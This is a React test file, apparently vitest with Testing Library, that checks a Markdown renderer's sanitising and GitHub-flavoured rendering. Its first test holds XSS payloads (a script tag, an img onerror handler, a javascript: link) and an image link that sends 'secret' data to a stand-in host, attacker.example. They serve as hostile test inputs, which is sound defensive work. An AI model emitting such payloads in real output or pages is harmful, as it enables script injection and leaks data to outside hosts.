import { render, screen } from '@testing-library/react'
import { describe, expect, it } from 'vitest'
import { Markdown } from './Markdown'

describe('Markdown', () => {
  it('drops raw HTML and unsafe links, and never loads images', () => {
    const { container } = render(
      <Markdown
        text={[
          '<script>alert(1)</script><img src=x onerror=alert(1)>',
          '[click](javascript:alert(1)) [local](/api/secret) [docs](https://example.com/docs)',
          '![exfil](https://attacker.example/p.png?data=secret)',
        ].join('\n\n')}
      />,
    )

    expect(container.querySelector('script')).toBeNull()
    expect(container.querySelector('img')).toBeNull()
    expect(container.innerHTML).not.toContain('onerror')
    expect(container.innerHTML).not.toContain('javascript:')
    expect(screen.getByText('click').closest('a')?.getAttribute('href') ?? '').toBe('')
    expect(screen.getByText('local').closest('a')?.getAttribute('href') ?? '').toBe('')
    const docs = screen.getByRole('link', { name: 'docs' })
    expect(docs).toHaveAttribute('href', 'https://example.com/docs')
    expect(docs).toHaveAttribute('rel', 'noreferrer noopener')
    expect(screen.getByRole('link', { name: '[image: exfil]' })).toHaveAttribute('href', 'https://attacker.example/p.png?data=secret')
  })

  it('renders GitHub-flavoured Markdown: lists, code, tables and task items', () => {
    render(<Markdown text={'## Plan\n\n1. Add `form`\n2. Done\n\n| AC | Status |\n|---|---|\n| AC-1 | met |\n\n- [x] wired'} />)

    expect(screen.getByText('Plan')).toBeInTheDocument()
    expect(screen.getAllByRole('listitem')).toHaveLength(3)
    expect(screen.getByText('form').tagName).toBe('CODE')
    expect(screen.getByRole('table')).toHaveTextContent('AC-1')
    expect(screen.getByRole('checkbox')).toBeChecked()
  })
})
